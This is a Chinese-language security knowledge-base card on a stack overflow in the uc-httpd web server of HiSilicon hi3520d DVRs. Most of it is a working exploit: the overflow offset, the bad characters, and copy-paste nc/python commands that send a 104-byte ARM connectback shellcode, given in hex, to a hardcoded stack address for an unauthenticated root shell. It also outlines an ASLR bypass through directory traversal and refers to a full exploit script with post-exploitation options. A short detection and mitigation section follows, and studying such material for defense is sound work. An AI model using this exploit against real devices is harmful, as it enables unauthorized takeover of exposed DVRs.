---
id: iot-hisilicon-dvr-uc-httpd-get-path-stack-overflow-arm-shellcode
title: HiSilicon DVR Sofia/uc-httpd 内置 Web 服务 GET 路径栈溢出（无 canary、栈可执行）：覆盖 $pc 跳 ARM connectback shellcode 未授权 root RCE
type: scenario
domain: iot
path: iot
technique: hisilicon-sofia-http-get-path-stack-overflow-arm-shellcode
tags:
- iot
- dvr
- hisilicon
- uc-httpd
- httpd
- stack-overflow
- arm
- shellcode
- aslr
- rce
- firmware
- reverse-engineering
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:44:42+08:00'
  notes: 已对照原文全文核对：GET 请求行路径溢出、偏移 299、$pc=0x7a797876、payload 起于 $sp+0x14、坏字符 00 0d 20 26 3f、299 字节限制、104 字节 ARM connectback shellcode 十六进制与原文一致；STACK rwx 与 randomize_va_space=2、ASLR 关闭实测栈址 0x5a26f3d8 均照录原文；原文无受影响版本与 CVE 编号。
url: /docs/iot/iot-hisilicon-dvr-uc-httpd-get-path-stack-overflow-arm-shellcode/
draft: false
kb_aliases:
- Sofia HTTP 栈溢出
- uc-httpd 1.0.0 栈溢出
- HiSilicon DVR 缓冲区溢出
- Hi3520d RCE
- GET 请求行栈溢出
- ARM connectback shellcode
- pwn_hisilicon_dvr.py
---

## 一句话结论

hi3520d DVR 的 `/var/Sofia`（80/tcp，响应头 `Server: uc-httpd 1.0.0`）处理 `GET <path> HTTP` 时把请求路径无长度限制地拷入栈缓冲区，路径从偏移 299 字节起覆盖返回地址；栈可执行（`STACK` 段 flags rwx）且无 canary，把 `$pc` 改成栈上 ARM connectback shellcode 的地址即可以 root 身份未授权远程代码执行。

## 原理

- **溢出点**：`GET ` + 路径 + ` HTTP` 的请求行中，路径超长即触发栈溢出。原文用 `"0123" + "a"*(299-4) + "wxyz"` 验证：崩溃时 `$pc = 0x7a797876`（little-endian 的 `"wxyz"` 为 `0x7a797877`，ARM 取 PC 时最低位被清/减 1），且注入内容（`"0123aaa..."`）从 `$sp + 0x14` 开始，说明第 299 字节起是保存的返回地址。
- **保护状态**：`/var/Sofia` 为静态链接、stripped 的 32 位 ARM ELF；无 stack canary（PC 才能被直接覆盖）；`STACK` 段 `flags rwx`（栈可执行，shellcode 无需 ROP）；ASLR 默认开启（`/proc/sys/kernel/randomize_va_space = 2`），关闭时栈地址固定（原文一次实测 `0x5a26f3d8`）。
- **shellcode 约束**：路径长度上限 299 字节；坏字符 `0x00`、`0x0d`、`0x20`、`0x26`、`0x3f`（空格会截断请求行、`?`/`&` 等会被 HTTP 语义影响）；通用 shellcode 编码器解决不了，原文手写 104 字节 ARM(→Thumb) shellcode：`socket(2,1,0)` → `connect(192.168.88.100:31337)` → 循环 `dup2` 到全部 fd → `execve("/bin/sh")`，以 connectback 方式避开“无回显”。
- **完整利用链**：只经 80/tcp；先经目录遍历读 `/proc` 拿 Sofia 的 PID、读 `/proc/<pid>/smaps` 定位栈区基址绕过 ASLR，再发溢出请求跳栈上 shellcode 得 root shell（原文有完整利用脚本）。
- **权限**：设备无权限分离，`/etc/passwd` 只有 root，应用进程即 root，拿到代码执行即完全控制。

## 触发条件

- 目标运行 HiSilicon Sofia 固件（hi3520d，80/tcp 为 uc-httpd 1.0.0）。
- 攻击者能访问 80/tcp（该类设备常把该端口端口转发到公网）。
- ASLR 关闭时可直接打；ASLR 开启时需要栈地址泄漏（配合本固件自身的目录遍历读 `/proc/<pid>/smaps` 绕过）。
- 载荷受 299 字节与坏字符（`00 0d 20 26 3f`）限制。

## 利用步骤

1. 指纹：`echo -ne 'GET / HTTP' | nc <ip> 80`，看 `Server: uc-httpd 1.0.0`。
2. 探测溢出：`python -c 'print "GET " + "a"*1000 + " HTTP"' | nc <ip> 80`，设备进程 SIGSEGV（有 watchdog，约 1 分钟未运行会重启设备）。
3. 定位偏移：`GET ` + `"0123"` + `"a"*(299-4)` + `"wxyz"` + ` HTTP`，gdb（`gdbserver` attach 或直接）看 `$pc=0x7a797876`，确认 payload 起于 `$sp+0x14`。
4. 生成/取用 104 字节 ARM connectback shellcode（socket/connect/dup2/execve，规避坏字符，原文十六进制见 PoC）。
5. ASLR 关闭时确定栈上地址，把返回地址（路径第 299..302 字节）写成 shellcode 地址；ASLR 开启时先用目录遍历读 `/proc/<pid>/smaps` 定位栈区基址再算 shellcode 地址（见关联卡）。
6. 本地监听 connectback 端口（原文 `nc -nvlp 31337`），发送载荷，获得 root shell。

## PoC

```
# 1) 触发溢出 / 定位 $pc
python -c 'print "GET " + "a"*1000 + " HTTP"' | nc 192.168.88.127 80
python -c 'print "GET " + "0123" + "a"*(299-4) + "wxyz" + " HTTP"' | nc 192.168.88.127 80

# 2) ASLR 关闭时的可用载荷（0x5a26f3d8 是原文靶机实测栈址，实际需按目标调整）
python -c 'shellcode = "01108fe211ff2fe111a18a78013a8a700221081c0121921a0f02193701df061c0ba102230b801022023701df3e270137c821301c01df0139fbd507a0921ac27105b469460b2701df0127381c01dfc046ffff7b69c0a858642f62696e2f736858deadbeef".decode("hex"); print "GET " + shellcode + "a"*(299-len(shellcode)) + "\xd8\xf3\x26\x5a" + " HTTP"' | nc 192.168.88.127 80
```

- shellcode 为 104 字节；`socket/connect/dup2/execve`，connectback 到 `192.168.88.100:31337`（sockaddr 中端口字节由 shellcode 自减 1 得到 `0x7a69`）。
- 原文实测结果：Sofia 执行 `execve("/bin/sh")`（BusyBox），监听端收到来自设备的连接。

## 变体与关联

- ASLR 开启时的绕过：[[iot-hisilicon-dvr-proc-pid-smaps-stack-leak-aslr-bypass]]（目录遍历读 `/proc/<pid>/smaps` 推断栈区基址）。
- 前置/配套场景：[[iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read]]。
- 同固件其他入口：[[iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9]]、[[iot-hisilicon-dvr-9527-console-any-account-root-shell]]。
- 变体：`--offset` 可调栈偏移；利用脚本 `pwn_hisilicon_dvr.py` 带 `-p`（重启 DVR 应用保活）、`-u`（上传 dropbear）等后渗透选项。

## 检测与防御

- 检测：80/tcp 日志出现长度数百字节以上的 GET 请求行/URI；Sofia 进程 SIGSEGV 反复崩溃并触发看门狗重启；设备异常外联（connectback 端口）；`Server: uc-httpd 1.0.0` 指纹暴露在公网。
- 防御：厂商无补丁（2016 年底通知后未回应），实际处置为网络隔离或替换设备；可做缓解：对请求行长度做硬限制、开启栈 canary/NX、关闭 80/tcp 公网映射、出站白名单阻断异常连接。
